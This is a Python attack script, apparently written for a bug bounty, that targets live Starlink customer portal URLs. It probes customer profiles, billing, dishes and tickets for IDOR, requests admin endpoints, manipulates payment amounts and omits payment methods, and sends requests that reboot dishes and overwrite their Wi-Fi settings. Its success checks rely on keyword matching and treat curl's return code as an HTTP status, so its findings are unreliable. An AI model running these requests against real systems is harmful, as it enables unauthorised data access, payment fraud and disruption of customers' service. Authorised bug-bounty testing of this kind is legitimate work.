#!/usr/bin/env python3
"""
Starlink Customer Portal Business Logic Tester
Targets: Starlink customer portal (billing, service, dish management)
Capabilities: IDOR testing on customer records/billing/service tickets/dish data,
Horizontal privilege escalation (access other customers' data),
Vertical privilege escalation (admin endpoints),
Payment flow testing (amount manipulation, bypass),
Service management API (dish control, network config)
Output: Test cases + findings
"""

import json
import sys
import time
import re
import subprocess
from urllib.parse import urlparse, quote_plus
from pathlib import Path

# Target Starlink customer portal URLs
STARLINK_PORTAL_URLS = [
    "https://account.starlink.com",
    "https://www.starlink.com/account",
    "https://api.starlink.com",
]

# Customer portal API endpoints (common patterns for Starlink)
PORTAL_API_ENDPOINTS = [
    "/api/v1/customer",
    "/api/v1/customer/profile",
    "/api/v1/customer/billing",
    "/api/v1/customer/services",
    "/api/v1/customer/dishes",
    "/api/v1/customer/tickets",
    "/api/v1/customer/orders",
    "/api/v1/customer/subscriptions",
    "/api/v1/customer/payments",
    "/api/v1/customer/addresses",
    "/api/v1/customer/notifications",
    "/api/v1/customer/usage",
    "/api/v1/customer/referrals",
]

# Admin/privileged endpoints (vertical escalation targets)
ADMIN_ENDPOINTS = [
    "/api/v1/admin/customers",
    "/api/v1/admin/billing",
    "/api/v1/admin/dishes",
    "/api/v1/admin/services",
    "/api/v1/admin/tickets",
    "/api/v1/admin/stats",
    "/api/v1/admin/config",
    "/api/v1/internal",
    "/api/v1/management",
]

# Dish/service management endpoints
DISH_ENDPOINTS = [
    "/api/v1/dish",
    "/api/v1/dish/status",
    "/api/v1/dish/config",
    "/api/v1/dish/reboot",
    "/api/v1/dish/stats",
    "/api/v1/dish/obstructions",
    "/api/v1/dish/location",
    "/api/v1/dish/wifi",
    "/api/v1/dish/network",
]

# Test customer data (owned test accounts only - placeholder IDs)
TEST_CUSTOMERS = [
    {"customer_id": "cust_test_001", "email": "customer1@test.com"},
    {"customer_id": "cust_test_002", "email": "customer2@test.com"},
]

TEST_DISHES = [
    "dish_test_001",
    "dish_test_002",
    "dish_test_003",
]

TEST_TICKETS = [
    "ticket_test_001",
    "ticket_test_002",
]

TEST_SUBSCRIPTIONS = [
    "sub_test_001",
    "sub_test_002",
]


def fetch_url(url, headers=None, timeout=10):
    """Fetch URL with optional headers via curl."""
    try:
        cmd = ["curl", "-s", "-k", "-m", str(timeout), "-D", "-"]
        if headers:
            for k, v in headers:
                cmd.extend(["-H", f"{k}: {v}"])
        cmd.extend(["--", url])
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout+5)
        output = result.stdout
        header_end = output.find("\r\n\r\n")
        if header_end != -1:
            headers_str = output[:header_end]
            body = output[header_end+4:]
        else:
            headers_str = ""
            body = output
        return body, headers_str, result.stderr, result.returncode
    except Exception as e:
        return "", "", str(e), -1


def fetch_url_post(url, payload, headers=None, timeout=15):
    """POST request with payload."""
    try:
        cmd = ["curl", "-s", "-k", "-m", str(timeout), "-X", "POST", "-D", "-"]
        if headers:
            for k, v in headers:
                cmd.extend(["-H", f"{k}: {v}"])
        cmd.extend(["-d", payload, "--", url])
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout+5)
        output = result.stdout
        header_end = output.find("\r\n\r\n")
        if header_end != -1:
            headers_str = output[:header_end]
            body = output[header_end+4:]
        else:
            headers_str = ""
            body = output
        return body, headers_str, result.stderr, result.returncode
    except Exception as e:
        return "", "", str(e), -1


def test_idor_customer_profile(base_url):
    """Test IDOR on customer profile data."""
    results = []
    for customer in TEST_CUSTOMERS:
        # Try accessing profile with customer_id parameter
        urls_to_test = [
            f"{base_url}/api/v1/customer/profile?customer_id={customer['customer_id']}",
            f"{base_url}/api/v1/customer/{customer['customer_id']}",
            f"{base_url}/api/v1/customer/profile/{customer['customer_id']}",
        ]
        for url in urls_to_test:
            body, headers, stderr, rc = fetch_url(url)
            results.append({
                "customer_id": customer["customer_id"],
                "url": url,
                "status": rc,
                "response_size": len(body),
                "exposes_pii": any(key in body.lower() for key in ["email", "name", "phone", "address", "ssn", "dob"]),
                "exposes_billing": any(key in body.lower() for key in ["billing", "payment", "card", "invoice"]),
            })
    return results


def test_idor_billing(base_url):
    """Test IDOR on billing/invoice data."""
    results = []
    for customer in TEST_CUSTOMERS:
        urls_to_test = [
            f"{base_url}/api/v1/customer/billing?customer_id={customer['customer_id']}",
            f"{base_url}/api/v1/customer/{customer['customer_id']}/billing",
            f"{base_url}/api/v1/billing/customer/{customer['customer_id']}",
        ]
        for url in urls_to_test:
            body, headers, stderr, rc = fetch_url(url)
            results.append({
                "customer_id": customer["customer_id"],
                "url": url,
                "status": rc,
                "response_size": len(body),
                "exposes_invoices": "invoice" in body.lower(),
                "exposes_payment_methods": any(key in body.lower() for key in ["payment_method", "card", "bank", "stripe"]),
                "exposes_amounts": "amount" in body.lower() or "total" in body.lower(),
            })
    return results


def test_idor_services(base_url):
    """Test IDOR on service/subscription data."""
    results = []
    for customer in TEST_CUSTOMERS:
        urls_to_test = [
            f"{base_url}/api/v1/customer/services?customer_id={customer['customer_id']}",
            f"{base_url}/api/v1/customer/{customer['customer_id']}/services",
        ]
        for url in urls_to_test:
            body, headers, stderr, rc = fetch_url(url)
            results.append({
                "customer_id": customer["customer_id"],
                "url": url,
                "status": rc,
                "response_size": len(body),
                "exposes_services": "service" in body.lower() or "subscription" in body.lower(),
                "exposes_dish_data": "dish" in body.lower() or "terminal" in body.lower(),
            })
    return results


def test_idor_dishes(base_url):
    """Test IDOR on dish/terminal data."""
    results = []
    for dish_id in TEST_DISHES:
        urls_to_test = [
            f"{base_url}/api/v1/dish/{dish_id}",
            f"{base_url}/api/v1/customer/dishes/{dish_id}",
            f"{base_url}/api/v1/dish/{dish_id}/status",
            f"{base_url}/api/v1/dish/{dish_id}/config",
        ]
        for url in urls_to_test:
            body, headers, stderr, rc = fetch_url(url)
            results.append({
                "dish_id": dish_id,
                "url": url,
                "status": rc,
                "response_size": len(body),
                "exposes_config": "config" in body.lower() or "settings" in body.lower(),
                "exposes_location": "location" in body.lower() or "lat" in body.lower() or "lon" in body.lower(),
                "exposes_network": "wifi" in body.lower() or "network" in body.lower() or "ssid" in body.lower(),
            })
    return results


def test_idor_tickets(base_url):
    """Test IDOR on support tickets."""
    results = []
    for ticket_id in TEST_TICKETS:
        urls_to_test = [
            f"{base_url}/api/v1/customer/tickets/{ticket_id}",
            f"{base_url}/api/v1/tickets/{ticket_id}",
        ]
        for url in urls_to_test:
            body, headers, stderr, rc = fetch_url(url)
            results.append({
                "ticket_id": ticket_id,
                "url": url,
                "status": rc,
                "response_size": len(body),
                "exposes_conversation": "message" in body.lower() or "conversation" in body.lower(),
                "exposes_pii": any(key in body.lower() for key in ["email", "name", "phone", "address"]),
            })
    return results


def test_payment_flow(base_url):
    """Test payment flow bypass and amount manipulation."""
    results = []
    
    # Test various amounts
    test_amounts = ["0.01", "1", "999999", "-1", "0"]
    
    for amount in test_amounts:
        payload = json.dumps({
            "amount": amount,
            "currency": "USD",
            "customer_id": TEST_CUSTOMERS[0]["customer_id"],
            "payment_method_id": "pm_test_fake"
        })
        
        urls_to_test = [
            f"{base_url}/api/v1/payment",
            f"{base_url}/api/v1/customer/payments",
            f"{base_url}/api/v1/billing/pay",
        ]
        
        for url in urls_to_test:
            body, headers, stderr, rc = fetch_url_post(url, payload, [("Content-Type", "application/json")])
            results.append({
                "amount": amount,
                "url": url,
                "status": rc,
                "response_preview": body[:200],
                "note": f"Test amount manipulation: {amount}"
            })
    
    # Test payment method bypass
    bypass_payloads = [
        {"payment_method_id": "pm_bypass", "amount": "100"},
        {"payment_method_id": "", "amount": "100"},
        {"payment_method_id": None, "amount": "100"},
        {"amount": "100"},  # Missing payment method
    ]
    
    for bp in bypass_payloads:
        payload = json.dumps(bp)
        url = f"{base_url}/api/v1/payment"
        body, headers, stderr, rc = fetch_url_post(url, payload, [("Content-Type", "application/json")])
        results.append({
            "test": "payment_bypass",
            "payload": bp,
            "url": url,
            "status": rc,
            "response_preview": body[:200],
        })
    
    return results


def test_authz_horizontal(base_url):
    """Test horizontal privilege escalation - access another customer's account."""
    results = []
    
    # Test accessing customer endpoints with different IDs
    for customer in TEST_CUSTOMERS:
        urls_to_test = [
            f"{base_url}/api/v1/customer/{customer['customer_id']}",
            f"{base_url}/api/v1/customer/profile/{customer['customer_id']}",
            f"{base_url}/api/v1/customer/billing/{customer['customer_id']}",
            f"{base_url}/api/v1/customer/services/{customer['customer_id']}",
            f"{base_url}/api/v1/customer/dishes/{customer['customer_id']}",
        ]
        
        for url in urls_to_test:
            body, headers, stderr, rc = fetch_url(url)
            results.append({
                "customer_id": customer["customer_id"],
                "url": url,
                "status": rc,
                "response_size": len(body),
                "exposes_other_data": any(key in body.lower() for key in 
                    ["email", "name", "address", "phone", "dish", "service", "billing", "subscription"]),
            })
    
    return results


def test_authz_vertical(base_url):
    """Test vertical privilege escalation - regular user accessing admin functions."""
    results = []
    
    for endpoint in ADMIN_ENDPOINTS:
        url = f"{base_url}{endpoint}"
        body, headers, stderr, rc = fetch_url(url)
        results.append({
            "endpoint": endpoint,
            "url": url,
            "status": rc,
            "response_size": len(body),
            "exposes_admin_data": any(key in body.lower() for key in 
                ["admin", "secret", "key", "token", "password", "internal", "config", "all_customers"]),
            "exposes_customer_list": "customer" in body.lower() and ("list" in body.lower() or "all" in body.lower()),
        })
    
    return results


def test_dish_control(base_url):
    """Test dish control/management API."""
    results = []
    
    # Test dish reboot (potential DoS)
    for dish_id in TEST_DISHES:
        payload = json.dumps({"action": "reboot"})
        url = f"{base_url}/api/v1/dish/{dish_id}/reboot"
        body, headers, stderr, rc = fetch_url_post(url, payload, [("Content-Type", "application/json")])
        results.append({
            "dish_id": dish_id,
            "action": "reboot",
            "url": url,
            "status": rc,
            "response_preview": body[:200],
        })
    
    # Test config modification
    for dish_id in TEST_DISHES:
        payload = json.dumps({
            "wifi": {"ssid": "hacked", "password": "password123"},
            "network": {"dns": "8.8.8.8"}
        })
        url = f"{base_url}/api/v1/dish/{dish_id}/config"
        body, headers, stderr, rc = fetch_url_post(url, payload, [("Content-Type", "application/json")])
        results.append({
            "dish_id": dish_id,
            "action": "config_update",
            "url": url,
            "status": rc,
            "response_preview": body[:200],
        })
    
    return results


def scan_portal(base_url):
    """Scan customer portal for business logic vulnerabilities."""
    findings = {
        "base_url": base_url,
        "idor_profile": {},
        "idor_billing": {},
        "idor_services": {},
        "idor_dishes": {},
        "idor_tickets": {},
        "payment_flow": {},
        "authz_horizontal": {},
        "authz_vertical": {},
        "dish_control": {},
        "cvss_estimate": "0.0",
        "timestamp": time.time(),
    }
    
    print(f"[-portal] Scanning {base_url} for IDOR on customer profiles...", flush=True)
    findings["idor_profile"] = test_idor_customer_profile(base_url)
    
    print(f"[-portal] Scanning {base_url} for IDOR on billing...", flush=True)
    findings["idor_billing"] = test_idor_billing(base_url)
    
    print(f"[-portal] Scanning {base_url} for IDOR on services...", flush=True)
    findings["idor_services"] = test_idor_services(base_url)
    
    print(f"[-portal] Scanning {base_url} for IDOR on dishes...", flush=True)
    findings["idor_dishes"] = test_idor_dishes(base_url)
    
    print(f"[-portal] Scanning {base_url} for IDOR on tickets...", flush=True)
    findings["idor_tickets"] = test_idor_tickets(base_url)
    
    print(f"[-portal] Scanning {base_url} for payment flow issues...", flush=True)
    findings["payment_flow"] = test_payment_flow(base_url)
    
    print(f"[-portal] Scanning {base_url} for horizontal authz...", flush=True)
    findings["authz_horizontal"] = test_authz_horizontal(base_url)
    
    print(f"[-portal] Scanning {base_url} for vertical authz...", flush=True)
    findings["authz_vertical"] = test_authz_vertical(base_url)
    
    print(f"[-portal] Scanning {base_url} for dish control...", flush=True)
    findings["dish_control"] = test_dish_control(base_url)
    
    # CVSS estimate
    findings["cvss_estimate"] = calculate_cvss_portal(findings)
    
    return findings


def calculate_cvss_portal(findings):
    """Estimate CVSS for portal findings."""
    score = 0.0
    
    # IDOR on profile
    for r in findings.get("idor_profile", []):
        if r.get("status") == 200 and r.get("exposes_pii"):
            score += 7.0
            break
    
    # IDOR on billing
    for r in findings.get("idor_billing", []):
        if r.get("status") == 200 and (r.get("exposes_invoices") or r.get("exposes_payment_methods")):
            score += 8.0
            break
    
    # IDOR on dishes (location tracking)
    for r in findings.get("idor_dishes", []):
        if r.get("status") == 200 and r.get("exposes_location"):
            score += 7.5
            break
    
    # Payment flow bypass
    for r in findings.get("payment_flow", []):
        if r.get("status") in [200, 201] and "success" in r.get("response_preview", "").lower():
            score += 9.0
            break
    
    # Horizontal authz
    for r in findings.get("authz_horizontal", []):
        if r.get("status") == 200 and r.get("exposes_other_data"):
            score += 7.0
            break
    
    # Vertical authz
    for r in findings.get("authz_vertical", []):
        if r.get("status") == 200 and (r.get("exposes_admin_data") or r.get("exposes_customer_list")):
            score += 8.5
            break
    
    # Dish control
    for r in findings.get("dish_control", []):
        if r.get("status") in [200, 201]:
            score += 8.0
            break
    
    return round(min(score, 10.0), 1)


def main():
    """Main entry point."""
    all_results = {}
    
    for base_url in STARLINK_PORTAL_URLS:
        print(f"[-portal] Starting Starlink Customer Portal scan on {base_url}", flush=True)
        findings = scan_portal(base_url)
        all_results[base_url] = findings
        time.sleep(2)
    
    # Write JSON report
    report_path = Path("/home/chato/chato-desk/second-brain/task-force-null/missions/spacex-bugbounty-2025-11-29/tools/results/portal-spacex-report.json")
    with open(report_path, "w") as f:
        json.dump(all_results, f, indent=2)
    
    print(f"\n[-portal] Customer portal scan complete. Report written to: {report_path}", flush=True)
    for url, findings in all_results.items():
        cvss = findings.get("cvss_estimate", "0.0")
        print(f"  {url}: CVSS={cvss}")


if __name__ == "__main__":
    main()